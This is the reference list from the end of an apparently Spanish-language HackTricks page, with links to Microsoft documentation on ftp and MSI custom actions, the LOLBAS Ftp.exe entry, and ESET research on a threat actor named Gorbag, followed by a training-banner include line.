- [13] [Microsoft Learn - comando ftp](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS - Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn - Tipo de acción personalizada 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn - Opciones de procesamiento de retorno de acciones personalizadas](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin - Gorbag: Orcos en la frontera (documento técnico)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [Investigación de ESET - Gorbag: Orcos en la frontera recopilan información de inteligencia de Ucrania](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
